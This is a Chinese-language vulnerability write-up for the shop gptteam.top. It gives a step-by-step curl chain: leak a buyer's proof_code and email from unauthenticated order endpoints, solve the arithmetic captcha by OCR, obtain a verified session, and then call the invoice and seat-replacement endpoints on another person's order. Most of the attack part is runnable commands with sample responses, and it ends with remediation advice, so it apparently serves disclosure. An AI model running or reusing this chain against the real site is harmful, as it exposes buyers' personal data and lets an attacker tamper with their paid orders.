# gptteam.top：proof_code 泄露 → verify 拿 verified 状态 → 订单操作接口鉴权通过

## 0. 面与指纹（复现前先确认）
- Cloudflare 前置（`server: cloudflare`、`cf-ray`），源站 FastAPI：校验失败回 `{"detail": ...}`，方法不允许回 405 `{"detail":"Method Not Allowed"}`。
- 会话是 Flask itsdangerous 签名 cookie：`session=<base64(payload)>.<ts>.<hmac>`，payload 明文含 `lookup_pass` 与 `verified_orders`。
- `GET /health` → 200 `{"status":"healthy"}`；`/openapi.json`、`/docs`、`/redoc` 均 404。
- `robots.txt` 直接列出：`/dealer`、`/shop/`、`/redeem/`、`/warranty/`、`/payment/`、`/api/`、`/health`。
- 前端契约在 `/static/js/shop.js`、`order.js`、`invoice.js`、`redeem.js`；关键调用：
  - `/shop/orders/verify`：`fetch('/shop/orders/verify',{body:JSON.stringify({order_id,proof})})`
  - `/shop/orders/{orderId}/replace`：`fetch(...,{method:'POST'})`，遇 403 才重新弹凭证框（`redeem.js` 的 `replaceCarForOrder`）。
  - `POST /shop/orders/{id}/replace` 不带 body 参数字段，凭证态完全依赖 session 里的 `verified_orders`。

## 1. 前置条件
- 仅需一个订单 token（32 位 base62，出现在订单结果页 URL `/shop/orders/{token}`；用户会把链接发给客服/朋友，也会进浏览器历史、Referer、代理/网关日志）。
- 无需账号、无需受害者配合、无需付款。
- 单 IP 有限流：连续约 12–20 次提交触发 `429 {"detail":"操作太频繁，请 21 秒后再试"}`，冷却 22–25s。
- 本机有代理环境变量时 curl 加 `--noproxy '*'`；Python 用 `ProxyHandler({})` 强制直连。

## 2. 复现步骤（自建订单 → 只用 token 完成整链）

### 2.1 选空位、锁座、下单（cookie jar 必须贯穿）
```bash
B=https://gptteam.top
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36'
EMAIL="chain$(date +%s)@example.com"

# 选一个 short.selectable=true 的 team_id
curl -sk --noproxy '*' -A "$UA" "$B/shop/cars?code=" | jq -r '.cars[] | select(.short.selectable==true) | "\(.team_id) \(.short.price)"' | head -1
# 例：5 4.33

curl -sk --noproxy '*' -A "$UA" -c /tmp/jar -X POST "$B/shop/locks" \
  -H 'Content-Type: application/json' \
  -d "{\"team_id\":5,\"seat_kind\":\"short\",\"email\":\"$EMAIL\"}"
# 200 {"success":true,"lock":{"team_id":5,"seat_kind":"short","kind":"select","expires_in":59,...}}

curl -sk --noproxy '*' -A "$UA" -b /tmp/jar -c /tmp/jar -X POST "$B/shop/orders" \
  -H 'Content-Type: application/json' \
  -d "{\"team_id\":5,\"seat_kind\":\"short\",\"email\":\"$EMAIL\",\"months\":1,\"tax_included\":true,\"invoice\":null}"
# 200 {"success":true,"order_url":"/shop/orders/<TOKEN>","pay_url":"https://openapi.alipay.com/...","out_trade_no":"T..."}
```
注意：`/shop/locks` 与 `/shop/orders` 之间必须复用同一个 cookie jar（`shop_holder` / session），否则下单报 `409 {"detail":"你还没选中位置，请先在车列表里选一个"}`。

### 2.2 无 Cookie 读 proof_code 与数字 order_id
```bash
TOKEN=<order_url 末段>

curl -sk --noproxy '*' "$B/shop/orders/$TOKEN/status"
# 200 {"success":true,"order":{"stage":"pending","email":"<买家邮箱>","amount":"4.67","proof_code":"JKJRB7",...}}

curl -sk --noproxy '*' "$B/shop/orders/$TOKEN/invoice"
# 200 {"success":true,"order_id":129,"paid":false,"order_email":"<买家邮箱>","amount":"4.67",...}
```

### 2.3 为订单邮箱签 lookup_pass（算术验证码）
```bash
curl -sk --noproxy '*' "$B/warranty/captcha"
# 200 {"token":"...","svg":"<svg ... 明文折线 ...>","expires_in":300}
# cairosvg 8x 渲染 + tesseract --psm 7/6/13 + ddddocr 投票；正则取 A op B；支持 + - ×
curl -sk --noproxy '*' -i -c /tmp/jar -b /tmp/jar -X POST "$B/warranty/check" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<订单邮箱>","code":null,"captcha_token":"<token>","captcha_answer":"16"}'
# 200 + Set-Cookie: session=...（payload: {"lookup_pass":{"email":"<订单邮箱>","until":...}}）
```

### 2.4 用泄露的 proof_code 过 verify
```bash
curl -sk --noproxy '*' -b /tmp/jar -c /tmp/jar -X POST "$B/shop/orders/verify" \
  -H 'Content-Type: application/json' \
  -d '{"order_id":129,"proof":"JKJRB7"}'
# 200 {"success":true,"verified_until":1794674090,"method":"proof"}
```
响应会重签 session，payload 变为：
```json
{"lookup_pass":{"email":"<订单邮箱>","until":1794672890},
 "verified_orders":{"129":1794674090}}
```
`verified_orders[order_id]` 就是后续发票/换车的 30 分钟通行证。

### 2.5 订单操作接口（换车）不再要求凭证
```bash
curl -sk --noproxy '*' -b /tmp/jar -X POST "$B/shop/orders/129/replace" \
  -H 'Content-Type: application/json' -d '{"team_id":5,"seat_kind":"short"}'
# 未付款订单：409 {"detail":"这笔订单没有在用的席位"}  ← 已越过鉴权/凭证层
# 已付款且有在用席位的订单：200 + team_info/renewed/expires_at
```
对照：同一 session 读发票：
```bash
curl -sk --noproxy '*' -b /tmp/jar "$B/shop/invoices/129"
# 200 {"order_id":129,"amount":"4.67","order_email":"<订单邮箱>","invoice":null,"files":[]}
```

## 3. 判据（缺一不算成立）
1. `/shop/orders/{token}/status` 在**完全不带 Cookie**时 200 且回显 `proof_code`。
2. `/shop/orders/{token}/invoice` 无 Cookie 回显数字 `order_id` 与 `order_email`。
3. `/warranty/check` 为任意邮箱下发 session，payload 解出 `lookup_pass.email` 等于该邮箱。
4. `/shop/orders/verify` 用上述 proof 返回 200 `success:true` + `verified_until` + `method:"proof"`；响应 Set-Cookie 的 payload 出现 `verified_orders{<order_id>:<ts>}`。
5. `/shop/orders/{id}/replace` 在同一 session 下不再返回 403 `请先输入这笔订单的购买凭证`（未付款单为 409 业务错误，已付款单为 200）。
6. `/shop/my-orders?email=<订单邮箱>` 带同一 session 显示该单 `verified:true, verified_until:<ts>`。

## 4. 失败原因排查
| 现象 | 原因 / 处理 |
|---|---|
| 下单 409 `你还没选中位置` | `/shop/locks` 与 `/shop/orders` 没用同一 cookie jar（缺 `shop_holder`/session） |
| `/shop/orders/{token}/status` 404 | token 复制错（32 位 base62，区分大小写）或订单已过期清理 |
| verify 400 `凭证不对，还可以试 N 次` | proof 错；每单仅 5 次，用尽后需换单 |
| verify 403 `请先完成验证码再查单` | session 的 `lookup_pass.email` 与订单邮箱不一致（大小写不敏感，其余字符必须一致） |
| replace 403 `请先输入这笔订单的购买凭证` | session 里没有该 order_id 的 `verified_orders`（verify 没成功，或用了别的 session/订单 id） |
| replace 409 `这笔订单没有在用的席位` | 凭证层已过；该订单未付款/无在用席位，属业务状态而非鉴权失败 |
| 429 `操作太频繁` | IP 级限流，sleep 22–25s |
| 验证码 OCR 读错 | SVG 噪声未按 stroke 过滤、渲染倍数 <8、把末尾 `=`/`?` 当运算符；只取 `A op B` |

## 5. 影响与边界
- 唯一保护层是「购买凭证 proof_code」，但同一接口族的无鉴权 `/status` 直接明文给出该码；攻击者拿到订单 token 即可在无受害者参与下完成：读邮箱 → 取 proof → verify → 调用订单操作（发票下载、换车/换席位）。
- 本轮以未付款自建订单复现到 replace 的 409 业务拒绝，证明鉴权层已通过；对已付款订单，同接口可执行发票文件下载与席位更换。
- 同一 token 还可无鉴权 `/close`（释放座位）与 `/invoice`（读买家邮箱/金额），token 能力 URL 问题见库内 #595；验证码→lookup_pass 见 #589；订单存在性/邮箱归属 oracle 与 verify→invoice 读链见 #600。
- 本条新增的是 **proof_code 泄露后 verify 成功写入 `verified_orders` 并能驱动 `/shop/orders/{id}/replace`** 这一段，前三条均未覆盖 replace 接口与 30 分钟凭证态的 session 结构。

## 6. 修复要点
1. `/shop/orders/{token}/status|invoice` 必须绑定下单会话或 lookup_pass，且响应体不含 `proof_code`。
2. 把 proof 拆成两种用途：账单备注给用户看，服务端凭据另发一次性 token。
3. `verified_orders` 的验证态应同时绑定 order_id、邮箱、下单会话，且对 replace/invoice 每次校验归属。
4. 对同一订单的 verify 失败次数与 replace 调用做服务端限流与告警。